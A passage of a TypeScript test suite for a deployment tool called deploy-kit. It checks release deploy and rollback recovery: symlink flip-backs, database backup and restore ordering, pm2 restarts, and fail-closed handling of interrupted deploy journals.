      postDeployChecks: [failingCheck('rollback')],
      deliveryEvent: { command: 'emit-event' },
    });
    expect(() => release.deployRelease(config, {}, ctx(runtime))).toThrow(/MANUAL RECOVERY REQUIRED/);
    expect(calls.join('\n')).toContain('post-deploy-rollback-failed');
    const event = JSON.parse(inputs.filter(({ command }) => command.includes('emit-event')).at(-1)?.input ?? '{}');
    expect(event.recovery).toEqual({ policy: 'rollback', outcome: 'rollback-failed', verified: false });
    expect(calls.filter((command) => command.includes('pm2 startOrRestart')).length).toBe(1);
  });

  it('refuses a new deploy after interruption during post-check rollback', () => {
    const { runtime, calls } = makeReleaseRuntime({
      stateContent: '{"phase":"post-deploy-rollback","releaseId":"a1b2c3d4e5f6-20260710T010000Z"}',
    });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/interrupted mid-"post-deploy-rollback"/);
    expect(calls.some((command) => command.includes('worktree add'))).toBe(false);
  });
});

describe('release deploy — preRestartChecks', () => {
  it('runs IMMEDIATELY BEFORE the pm2 restart, after the current flip', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const cfg = relConfig({ preRestartChecks: [{ name: 'port-safe', command: 'check-port' }] });
    const result = release.deployRelease(cfg, {}, ctx(runtime));
    expect(result.steps).toContain('pre-restart-check:port-safe');
    const flip = calls.findIndex((cmd) => /mv -Tf .*\/current/.test(cmd));
    const check = calls.findIndex((cmd) => cmd.includes('check-port'));
    const restart = calls.findIndex((cmd) => cmd.includes('pm2 startOrRestart'));
    expect(flip).toBeLessThan(check);
    expect(check).toBeLessThan(restart);
  });

  it('a failing preRestartCheck runs the flipped-phase recovery (flips current back)', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['check-port'] });
    const cfg = relConfig({ preRestartChecks: [{ name: 'port-safe', command: 'check-port' }] });
    expect(() => release.deployRelease(cfg, {}, ctx(runtime))).toThrow();
    // The check fails BEFORE the forward pm2 restart, so the only
    // `pm2 startOrRestart` seen is recovery's resume of the PREVIOUS release.
    expect(calls.filter((cmd) => cmd.includes('pm2 startOrRestart')).length).toBe(1);
    // two mv -Tf onto current: forward flip + recovery flip-back.
    expect(calls.filter((cmd) => /mv -Tf .*\/current/.test(cmd)).length).toBeGreaterThanOrEqual(2);
  });

  it('absent preRestartChecks is a strict no-op on the release path too', () => {
    const { runtime: r1, calls: c1 } = makeReleaseRuntime();
    release.deployRelease(relConfig(), {}, ctx(r1));
    const { runtime: r2, calls: c2 } = makeReleaseRuntime();
    release.deployRelease(relConfig({ preRestartChecks: [] }), {}, ctx(r2));
    expect(c2).toEqual(c1);
  });

  it('also gates release rollback, immediately before its restart', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const cfg = relConfig({ preRestartChecks: [{ name: 'port-safe', command: 'check-port' }] });
    release.rollbackRelease(cfg, {}, ctx(runtime));
    const check = calls.findIndex((cmd) => cmd.includes('check-port'));
    const restart = calls.findIndex((cmd) => cmd.includes('pm2 startOrRestart'));
    expect(check).toBeGreaterThanOrEqual(0);
    expect(check).toBeLessThan(restart);
  });
});

describe('release deploy — preMigrationChecks', () => {
  it('runs after candidate validation and before writers stop', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const cfg = relConfig({
      preMigrationChecks: [{ name: 'schema-rehearsal', command: 'run-rehearsal' }],
    });
    const result = release.deployRelease(cfg, {}, ctx(runtime));
    expect(result.steps).toContain('pre-migration-check:schema-rehearsal');
    const validate = calls.findIndex((command) => command.includes('check-prisma'));
    const rehearsal = calls.findIndex((command) => command.includes('run-rehearsal'));
    const stop = calls.findIndex((command) => command.includes('pm2 stop app'));
    expect(validate).toBeLessThan(rehearsal);
    expect(rehearsal).toBeLessThan(stop);
  });

  it('a failed rehearsal aborts with writers still online and no live backup', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['run-rehearsal'] });
    const cfg = relConfig({
      preMigrationChecks: [{ name: 'schema-rehearsal', command: 'run-rehearsal' }],
    });
    expect(() => release.deployRelease(cfg, {}, ctx(runtime))).toThrow(/run-rehearsal/);
    expect(calls.some((command) => command.includes('pm2 stop app'))).toBe(false);
    expect(calls.some((command) => command.includes('run-backup'))).toBe(false);
  });

  it('skips rehearsal with --skip-migrate', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const cfg = relConfig({
      preMigrationChecks: [{ name: 'schema-rehearsal', command: 'run-rehearsal' }],
    });
    release.deployRelease(cfg, { skipMigrate: true }, ctx(runtime));
    expect(calls.some((command) => command.includes('run-rehearsal'))).toBe(false);
  });
});

// PKG-135 Finding 5: `current` is flipped to the rollback target BEFORE
// preRestartChecks run. Before this fix, a failing check threw straight out
// of rollbackRelease() -- `current` was left pointing at the (unrestarted)
// rollback target while the ORIGINAL process, never restarted, was still
// what was actually serving traffic. The symlink and the running process
// disagreed, which is the worst state to be in mid-incident.
describe('release rollback — post-flip recovery (PKG-135 Finding 5)', () => {
  it('a failing preRestartCheck restores originalCurrent, leaving the symlink consistent with the running process', () => {
    const { runtime, calls, cfg } = makeReleaseRuntime({ fail: ['check-port'] });
    const rbCfg = relConfig({ preRestartChecks: [{ name: 'port-safe', command: 'check-port' }] });

    expect(() => release.rollbackRelease(rbCfg, {}, ctx(runtime)))
      .toThrow(/restored the original release/);

    // Assert the actual symlink target the recovery left behind, not just
    // that it threw: the LAST `ln -s` onto current must point at
    // originalCurrent (cfg.currentLink — what was live before this rollback
    // ever ran), not at the failed rollback target (cfg.previousLink).
    const flipsToPrevious = calls.filter((cmd) => cmd.includes(`ln -s ${cfg.previousLink} `));
    const flipsToOriginal = calls.filter((cmd) => cmd.includes(`ln -s ${cfg.currentLink} `));
    expect(flipsToPrevious.length).toBe(1); // the forward flip, before the check ran
    expect(flipsToOriginal.length).toBe(1); // the recovery flip-back
    const forwardFlipIdx = calls.findIndex((cmd) => cmd.includes(`ln -s ${cfg.previousLink} `));
    const recoveryFlipIdx = calls.findIndex((cmd) => cmd.includes(`ln -s ${cfg.currentLink} `));
    expect(recoveryFlipIdx).toBeGreaterThan(forwardFlipIdx); // the recovery flip landed LAST
    // The running process actually matches the restored symlink: pm2 WAS
    // restarted (by the recovery) after the flip-back, not just the pointer
    // moved — the check fails BEFORE the forward restart ever runs, so the
    // only `pm2 startOrRestart` seen is the recovery's resume of the ORIGINAL
    // release (same shape as the sibling forward-deploy recovery test above).
    expect(calls.filter((cmd) => cmd.includes('pm2 startOrRestart')).length).toBe(1);
    // No flip happened after the recovery one — the symlink is left settled.
    expect(calls.filter((cmd) => cmd.includes('ln -s')).length).toBe(2);
  });

  it('recovery also holds when the restore itself is imperfect — the failure is surfaced, not swallowed', () => {
    // The preRestartCheck fails (triggers recovery); the recovery's OWN
    // verification of the restored originalCurrent ALSO fails (health never
    // returns 200) — an imperfect restore. This must escalate loudly, not
    // silently report success or swallow the original cause.
    const { runtime } = makeReleaseRuntime({ fail: ['check-port', 'curl'] });
    const rbCfg = relConfig({ preRestartChecks: [{ name: 'port-safe', command: 'check-port' }] });
    expect(() => release.rollbackRelease(rbCfg, {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED/);
  });

  // PKG-135 Finding B: `activateSymlink(..., { tolerate: true })` neither
  // throws nor reports success/failure on its own -- a blind restart right
  // after it would restart PM2 against WHATEVER `current` still points at,
  // which may still be the rollback target that just failed its check. That
  // is worse than doing nothing. When the recovery's OWN symlink swap fails,
  // PM2 must NOT be touched at all.
  it('when the recovery symlink swap itself fails, PM2 is NOT restarted (never risks activating the failed rollback target)', () => {
    const probe = makeReleaseRuntime();
    const { runtime, calls } = makeReleaseRuntime({ fail: ['check-port', `ln -s ${probe.cfg.currentLink} `] });
    const rbCfg = relConfig({ preRestartChecks: [{ name: 'port-safe', command: 'check-port' }] });

    expect(() => release.rollbackRelease(rbCfg, {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED/);

    // The forward flip (to previous) succeeded; only the RECOVERY flip-back
    // (to originalCurrent / cfg.currentLink) failed. Confirm both actually
    // ran, so this test isn't vacuously passing because neither did.
    expect(calls.some((cmd) => cmd.includes(`ln -s ${probe.cfg.previousLink} `))).toBe(true);
    expect(calls.some((cmd) => cmd.includes(`ln -s ${probe.cfg.currentLink} `))).toBe(true);
    // PM2 must never have been restarted -- neither the forward restart
    // (never reached; the check fails first) nor a recovery restart onto a
    // `current` that may still point at the failed rollback target.
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('an unhealthy rollback target (no preRestartChecks involved) still recovers via the same shared path', () => {
    // Regression guard for the refactor that extracted `recoverFailedRollback`
    // out of this pre-existing branch — same behavior, now shared code.
    let verifyCwdCalls = 0;
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes('readlink -f /proc/')) {
          verifyCwdCalls += 1;
          return verifyCwdCalls <= 1 ? '/srv/app/releases/99999999cccc-20260101T000000Z' : rt.cfg.canonical;
        }
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    expect(() => release.rollbackRelease(relConfig(), {}, ctx(runtime))).toThrow(/restored the original release/);
  });
});

describe('release deploy — failure recovery by phase', () => {
  describe('safe-to-re-run line (PKG-224)', () => {
    const SAFE = 'No change was made to the live release on';
    const run = (fail: string[]) => {
      const { runtime } = makeReleaseRuntime({ fail });
      const infos: string[] = [];
      const log = { ...kit.makeLogger(() => {}, () => {}), info: (m: string) => infos.push(m) };
      try { release.deployRelease(relConfig(), {}, { ...ctx(runtime), log }); } catch { /* expected */ }
      return infos;
    };

    it('is logged when the failure is before anything on the target changed (install)', () => {
      expect(run(['npm ci']).some((m) => m.includes(SAFE) && m.includes('safe to re-run deploy'))).toBe(true);
    });

    it('is logged for a build failure too', () => {
      expect(run(['npm run build']).some((m) => m.includes(SAFE))).toBe(true);
    });

    it('is NOT logged once the writers were stopped (backup failure) or the DB was touched (migration failure)', () => {
      expect(run(['run-backup']).some((m) => m.includes(SAFE))).toBe(false);
      expect(run(['run-migrate']).some((m) => m.includes(SAFE))).toBe(false);
    });
  });

  // PKG-243: the backup hook runs captured; its output used to be dropped, leaving only the fixed message.
  it('a failing backup hook logs the tail of its stderr and stdout before the fixed error', () => {
    const stderr = [...Array.from({ length: 50 }, (_, i) => `noise ${i}`), 'EACCES: backup dir not writable'].join('\n');
    const { runtime } = makeReleaseRuntime({ failStdout: { 'run-backup': { stdout: 'partial stdout', stderr } } });
    const errors: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), error: (m: string) => errors.push(m) };
    expect(() => release.deployRelease(relConfig(), {}, { ...ctx(runtime), log })).toThrow(/Pre-migration database backup failed/);
    const text = errors.join('\n');
    expect(text).toContain('Backup hook stderr (last 40 of 51 lines)');
    expect(text).toContain('EACCES: backup dir not writable');
    expect(text).not.toContain('noise 0\n');
    expect(text).toContain('Backup hook stdout:');
    expect(text).toContain('partial stdout');
  });

  it('install failure: current keeps serving, apps never stopped, candidate quarantined', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['npm ci'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/npm ci/);
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => /mv -Tf .*\/current/.test(cmd))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('worktree remove --force'))).toBe(true);
  });

  it('build failure: quarantines candidate, never stops apps or flips', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['npm run build'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow();
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('worktree remove --force'))).toBe(true);
  });

  it('release-check failure: candidate quarantined before the disruptive window', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['check-prisma'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow();
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => /mv -Tf .*\/current/.test(cmd))).toBe(false);
  });

  it('backup failure (writers stopped, nothing migrated): resumes previous, no DB restore', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['run-backup'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/backup failed/);
    expect(calls.some((cmd) => cmd.includes('run-migrate'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    // previous release brought back via the stable ecosystem.
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(true);
  });

  it('migration failure: restores the DB backup and resumes the previous release', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['run-migrate'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow();
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(true);
    expect(calls.some((cmd) => cmd.includes("export DEPLOY_KIT_BACKUP_ID='/var/lib/smarthome/backups/smarthome-20260710T090000Z.db.gpg';"))).toBe(true);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(true);
  });

  // Same behavioural guard as DEPLOY_KIT_SHARED_DIR above: real restore hooks
  // observed in consumer configs are all simple single commands today (e.g.
  // `bash scripts/restore-db.sh --deploy-hook`), so the bare-assignment bug
  // does not currently bite in practice -- but the `export …; ` form costs
  // nothing and closes the same latent hole if a hook ever becomes compound.
  // This proves it survives a compound restore hook end-to-end through a real
  // shell, not just via a string match on the emitted command.
  it('DEPLOY_KIT_BACKUP_ID reaches a child process at the end of a real compound restore hook chain', () => {
    const { runtime, calls, cfg: host } = makeReleaseRuntime({ fail: ['run-migrate'] });
    const cfg = relConfig({
      hooks: {
        install: 'npm ci', build: 'npm run build', migrate: 'run-migrate', backup: 'run-backup',
        // Leads with `cd` (a regular, non-special builtin) -- see the
        // DEPLOY_KIT_SHARED_DIR behavioural test above for why that matters:
        // a `set -a`-first chain would pass even on the broken bare-assignment
        // code, since `set` is a POSIX special builtin.
        restore: `cd ${process.cwd()} && node -e "process.stdout.write(process.env.DEPLOY_KIT_BACKUP_ID || 'MISSING')"`,
      },
    });
    expect(() => release.deployRelease(cfg, {}, ctx(runtime))).toThrow();
    const emitted = calls.find((cmd) => cmd.includes('DEPLOY_KIT_BACKUP_ID') && cmd.includes('process.env'));
    expect(emitted).toBeDefined();
    const shellCommand = (emitted as string).replace(`cd /srv/app/${host.currentLink} &&`, `cd ${process.cwd()} &&`);
    const output = execSync(shellCommand, { shell: '/bin/sh', encoding: 'utf8' });
    expect(output).toBe('/var/lib/smarthome/backups/smarthome-20260710T090000Z.db.gpg');
  });

  it('activation verify failure (SHA mismatch): flips back, restores DB, resumes previous', () => {
    const { runtime, calls } = makeReleaseRuntime({ runningSha: 'deadbeefdeadbeef' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/verification failed/);
    // flip back onto current happened (there are two mv -Tf onto current: forward + back)
    expect(calls.filter((cmd) => /mv -Tf .*\/current/.test(cmd)).length).toBeGreaterThanOrEqual(2);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(true);
  });

  // PKG-135 Finding B's twin (deployRelease's OWN recover(), 'migrated'/
  // 'flipped'/'verify' phase — same bug as rollbackRelease's
  // recoverFailedRollback, just never fixed there the first time around).
  // This is the SUCCESSFUL-flip-back case, pinned explicitly as the no-
  // regression guard for that fix: the writers-stopped -> flip-back ->
  // DB-restore -> resume ORDER (the Codex #1 comment's sequencing) must be
  // completely unchanged.
  it('successful flip-back during recovery: writers-stopped -> flip-back -> DB-restore -> resume order is unchanged', () => {
    const { runtime, calls, cfg } = makeReleaseRuntime({ runningSha: 'deadbeefdeadbeef' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/verification failed/);

    const indicesOf = (needle: string) => calls.reduce<number[]>((acc, cmd, i) => {
      if (cmd.includes(needle)) acc.push(i);
      return acc;
    }, []);
    // `pm2 stop` and `pm2 startOrRestart` each appear TWICE: once in the
    // normal forward flow (pre-migration pause; restarting onto the
    // candidate, before verification ever runs) and once again inside
    // recovery (stopWritersConfirmed()'s own re-check; the resume of the
    // PREVIOUS release). We want recovery's OWN occurrences — the LAST of
    // each — not whichever comes first.
    const stopIdxs = indicesOf('pm2 stop');
    const resumeIdxs = indicesOf('pm2 startOrRestart');
    // The recovery flip-back's exact command: source = st.prevTarget
    // (cfg.currentLink — what WAS current before this deploy), destination =
    // `current` (tmp file ends in ".current"). Distinct from the FORWARD
    // path's own two symlink writes: flipping `current` to the NEW candidate
    // (different source) and updating the `previous` pointer to the old
    // current (same source, but destination "previous", tmp ends in
    // ".previous") — neither of those is this line.
    const flipBackIdx = calls.findIndex((cmd) => cmd.includes(`ln -s ${cfg.currentLink} /srv/app/.dk-swap.$$.current`));
    const restoreIdx = calls.findIndex((cmd) => cmd.includes('run-restore'));

    const recoveryStopIdx = stopIdxs[stopIdxs.length - 1];
    const recoveryResumeIdx = resumeIdxs[resumeIdxs.length - 1];
    expect(stopIdxs.length).toBe(2);
    expect(resumeIdxs.length).toBe(2);
    expect(flipBackIdx).toBeGreaterThanOrEqual(0);
    expect(recoveryStopIdx).toBeLessThan(flipBackIdx);
    expect(flipBackIdx).toBeLessThan(restoreIdx);
    expect(restoreIdx).toBeLessThan(recoveryResumeIdx);
  });

  // PKG-135 Finding B's twin, the actual fix: `activateSymlink(...,
  // { tolerate: true })` neither throws nor reports success on its own — the
  // ORIGINAL code threw the return value away here too and unconditionally
  // resumed the previous release next. If the flip-back itself fails,
  // `current` may still point at the failed CANDIDATE, and restarting PM2
  // would risk activating exactly that — worse than doing nothing. This
  // matters MORE here than in rollbackRelease: it fires when a deploy has
  // already failed mid-flight with a possibly-migrated database.
  it('a FAILING symlink flip-back during recovery does NOT resume the previous release, and surfaces MANUAL RECOVERY REQUIRED naming the still-active candidate', () => {
    const probe = makeReleaseRuntime();
    // Fails ONLY the recovery's flip-back (source = st.prevTarget /
    // cfg.currentLink, destination = `current`) — NOT the forward path's
    // OWN two symlink writes, which share the same source (updating the
    // `previous` pointer, destination "previous") or destination (flipping
    // `current` to the NEW candidate, different source) but never both.
    const { runtime, calls } = makeReleaseRuntime({
      runningSha: 'deadbeefdeadbeef', // forces the forward activation verify to fail -> triggers recover()
      fail: [`ln -s ${probe.cfg.currentLink} /srv/app/.dk-swap.$$.current`],
    });

    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED/);

    // The recovery flip-back was actually attempted (and failed) — this
    // isn't vacuously passing because it never ran.
    expect(calls.some((cmd) => cmd.includes(`ln -s ${probe.cfg.currentLink} /srv/app/.dk-swap.$$.current`))).toBe(true);
    // DB-restore decision, pinned: writers were already confirmed stopped
    // before the flip-back was ever attempted, so the restore is still safe
    // and STILL runs even though the flip-back failed — leaving a migrated
    // DB paired with code that may revert to pre-migration is its own hazard,
    // and this is a data operation, not a traffic-affecting one.
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(true);
    // What must NOT happen: a SECOND `pm2 startOrRestart` -- the recovery's
    // own resume of the previous release. The FIRST one is the forward
    // path's own restart onto the candidate (before verification ever runs,
    // which is what triggers recovery in the first place) and legitimately
    // still happens; only the recovery-triggered one must be suppressed.
    expect(calls.filter((cmd) => cmd.includes('pm2 startOrRestart')).length).toBe(1);
  });

  it('escalates to MANUAL RECOVERY REQUIRED when a migration failed AND the restore also fails', () => {
    const { runtime } = makeReleaseRuntime({ fail: ['run-migrate', 'run-restore'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/MANUAL RECOVERY REQUIRED/);
  });

  it('preflight refuses a migrate hook with no backup or no restore hook', () => {
    const noBackup = relConfig({ hooks: { install: 'npm ci', build: 'npm run build', migrate: 'run-migrate', backup: null, restore: 'run-restore' } });
    expect(() => release.deployRelease(noBackup, {}, ctx(makeReleaseRuntime().runtime))).toThrow(/requires a .backup. hook/);
    const noRestore = relConfig({ hooks: { install: 'npm ci', build: 'npm run build', migrate: 'run-migrate', backup: 'run-backup', restore: null } });
    expect(() => release.deployRelease(noRestore, {}, ctx(makeReleaseRuntime().runtime))).toThrow(/requires a .restore. hook/);
  });
});

describe('release deploy — safety hardening (Codex review fixes)', () => {
  it('aborts if DB writers cannot be CONFIRMED stopped (never backs up over live writers)', () => {
    const { runtime, calls } = makeReleaseRuntime({ stopIneffective: true });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/could not confirm|Could not confirm/i);
    expect(calls.some((cmd) => cmd.includes('run-backup'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('run-migrate'))).toBe(false);
  });

  it('durably journals state (atomic write) before the atomic flip', () => {
    const rt = makeReleaseRuntime();
    release.deployRelease(relConfig(), {}, ctx(rt.runtime));
    const c = rt.calls;
    const firstStateWrite = c.findIndex((cmd) => /deploy-kit-state\.json\.tmp.*&& mv -f/.test(cmd));
    const flip = c.findIndex((cmd) => /mv -Tf .*\/current/.test(cmd));
    expect(firstStateWrite).toBeGreaterThanOrEqual(0);
    expect(firstStateWrite).toBeLessThan(flip);
  });

  it('rollback flips back to the original release when the target is unhealthy', () => {
    let verifyCwdCalls = 0;
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        // First activation-verify (the rollback target) sees a stale cwd → unhealthy;
        // the flip-back verify (original) sees a good cwd → healthy.
        if (cmd.includes('readlink -f /proc/')) {
          verifyCwdCalls += 1;
          return verifyCwdCalls <= 1 ? '/srv/app/releases/99999999cccc-20260101T000000Z' : rt.cfg.canonical;
        }
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    expect(() => release.rollbackRelease(relConfig(), {}, ctx(runtime))).toThrow(/restored the original release/);
  });

  it('resumes the previous release after an interruption in the stopped phase', () => {
    const previous = 'releases/00000000aaaa-20260709T090000Z';
    const { runtime, calls } = makeReleaseRuntime({
      canonical: `/srv/app/${previous}`,
      currentLink: previous,
      stateContent: JSON.stringify({
        phase: 'stopped',
        releaseId: 'a1b2c3d4e5f6-20260710T010000Z',
        prevTarget: previous,
        migrated: false,
      }),
      fail: ['stop-after-recovery'],
    });
    const config = relConfig({
      preDeployChecks: [{ name: 'stop-after-recovery', command: 'stop-after-recovery' }],
    });

    expect(() => release.deployRelease(config, {}, ctx(runtime))).toThrow(/Pre-deploy check failed/);
    const resume = calls.findIndex((cmd) => cmd.includes('pm2 startOrRestart'));
    const nextDeploy = calls.findIndex((cmd) => cmd.includes('stop-after-recovery'));
    expect(resume).toBeGreaterThanOrEqual(0);
    expect(resume).toBeLessThan(nextDeploy);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('"phase":"recovered"'))).toBe(true);
  });

  // A stale migrated/flipped journal must fail closed before ANY new deploy work
  // begins, not just before the disruptive DB/symlink/PM2 ops above -- otherwise
  // a "no mutation" assertion could pass while the pipeline had already fetched
  // and materialized a new candidate release. `preDeployChecks` runs early
  // (right after the interrupted-recovery gate); configuring a named sentinel
  // there and asserting it never ran proves the pipeline never got past the
  // fail-closed throw, alongside the fetch/materialize commands it would reach next.
  const NEW_WORK_SENTINEL = { name: 'no-new-deploy-work', command: 'no-new-deploy-work' };
  const assertNoNewDeployWorkStarted = (calls: string[]) => {
    expect(calls.some((cmd) => cmd.includes('no-new-deploy-work'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('fetch --prune'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('worktree add --detach'))).toBe(false);
  };

  // A "migrated" journal means a backup was taken and writers were stopped for
  // the migration, though they may since have been resumed externally after the
  // interruption. deploy-kit cannot prove no writes have landed since that backup — a service
  // manager (e.g. PM2 resurrect replaying a previously saved dump) or an operator
  // may have already brought the old app back online. So this phase fails closed
  // on the NEXT deploy rather than auto-restoring: no backup restore, no symlink
  // rewrite, no PM2 stop/restart, no new release work.
  it('fails closed on an interrupted migrated phase (no auto-restore, no mutation)', () => {
    const previous = 'releases/00000000aaaa-20260709T090000Z';
    const backupId = '/var/lib/app/backups/pre-migration.db.gpg';
    const { runtime, calls } = makeReleaseRuntime({
      canonical: `/srv/app/${previous}`,
      currentLink: previous,
      stateContent: JSON.stringify({
        phase: 'migrated',
        releaseId: 'a1b2c3d4e5f6-20260710T010000Z',
        prevTarget: previous,
        backupId,
        migrated: true,
      }),
    });
    const config = relConfig({ preDeployChecks: [NEW_WORK_SENTINEL] });

    expect(() => release.deployRelease(config, {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED.*cannot prove no writes occurred after the pre-migration backup/s);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('ln -s'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('mv -Tf'))).toBe(false);
    assertNoNewDeployWorkStarted(calls);
  });

  it('fails closed on an interrupted flipped phase where the flip already landed (no auto-restore, no mutation)', () => {
    const previous = 'releases/00000000aaaa-20260709T090000Z';
    const releaseId = 'a1b2c3d4e5f6-20260710T010000Z';
    const backupId = '/var/lib/app/backups/pre-migration.db.gpg';
    const { runtime, calls } = makeReleaseRuntime({
      canonical: `/srv/app/releases/${releaseId}`,
      currentLink: `releases/${releaseId}`,
      stateContent: JSON.stringify({
        phase: 'flipped',
        releaseId,
        prevTarget: previous,
        backupId,
        migrated: true,
        flipped: true,
      }),
    });
    const config = relConfig({ preDeployChecks: [NEW_WORK_SENTINEL] });

    expect(() => release.deployRelease(config, {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED.*cannot prove no writes occurred after the pre-migration backup/s);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('ln -s'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('mv -Tf'))).toBe(false);
    assertNoNewDeployWorkStarted(calls);
  });

  // A code-only "flipped" journal (no migrate hook, migrated:false) has no
  // pre-migration backup and no post-backup writes to worry about. It still
  // fails closed per the all-flipped policy above, but for a different reason:
  // deploy-kit cannot trust the on-disk `current`/`previous` pointers against
  // whatever process is actually running without re-deriving that state by hand.
  it('fails closed on an interrupted flipped phase with no DB backup (code-only deploy)', () => {
    const previous = 'releases/00000000aaaa-20260709T090000Z';
    const releaseId = 'a1b2c3d4e5f6-20260710T010000Z';
    const { runtime, calls } = makeReleaseRuntime({
      canonical: `/srv/app/releases/${releaseId}`,
      currentLink: `releases/${releaseId}`,
      stateContent: JSON.stringify({
        phase: 'flipped',
        releaseId,
        prevTarget: previous,
        migrated: false,
      }),
    });
    const config = relConfig({ preDeployChecks: [NEW_WORK_SENTINEL] });

    expect(() => release.deployRelease(config, {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED/);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('ln -s'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('mv -Tf'))).toBe(false);
    assertNoNewDeployWorkStarted(calls);
  });

  // The atomic `mv -Tf` swap never landed (the process died before or during it),
  // so `current` still reads as the previous release even though the journal says
  // "flipped". deploy-kit must not treat that as evidence the flip is safely
  // undone — the journal is migrated:true, so it still cannot prove no writes have
  // landed since the pre-migration backup (a service manager or operator may have
  // brought the old app back online), so this still fails closed rather than being
  // special-cased as "effectively stopped".
  it('fails closed on the atomic-flip-not-landed case: phase flipped but live current still equals previous', () => {
    const previous = 'releases/00000000aaaa-20260709T090000Z';
    const releaseId = 'a1b2c3d4e5f6-20260710T010000Z';
    const backupId = '/var/lib/app/backups/pre-migration.db.gpg';
    const { runtime, calls } = makeReleaseRuntime({
      canonical: `/srv/app/${previous}`,
      currentLink: previous,
      stateContent: JSON.stringify({
        phase: 'flipped',
        releaseId,
        prevTarget: previous,
        backupId,
        migrated: true,
        flipped: false,
      }),
    });
    const config = relConfig({ preDeployChecks: [NEW_WORK_SENTINEL] });

    expect(() => release.deployRelease(config, {}, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED.*cannot prove no writes occurred after the pre-migration backup/s);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('ln -s'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('mv -Tf'))).toBe(false);
    assertNoNewDeployWorkStarted(calls);
  });

  // A "stopped" journal implies current was never touched. If the live pointer is
  // neither the recorded previous nor the candidate release, the on-host state
  // disagrees with the journal in a way deploy-kit cannot reconcile automatically.
  it('fails closed on an impossible pointer: stopped journal but current matches neither previous nor candidate', () => {
    const previous = 'releases/00000000aaaa-20260709T090000Z';
    const releaseId = 'a1b2c3d4e5f6-20260710T010000Z';
    const { runtime, calls } = makeReleaseRuntime({
      currentLink: 'releases/00000000cccc-20260708T090000Z', // neither previous nor the candidate
      stateContent: JSON.stringify({
        phase: 'stopped',
        releaseId,
        prevTarget: previous,
        migrated: false,
      }),
    });

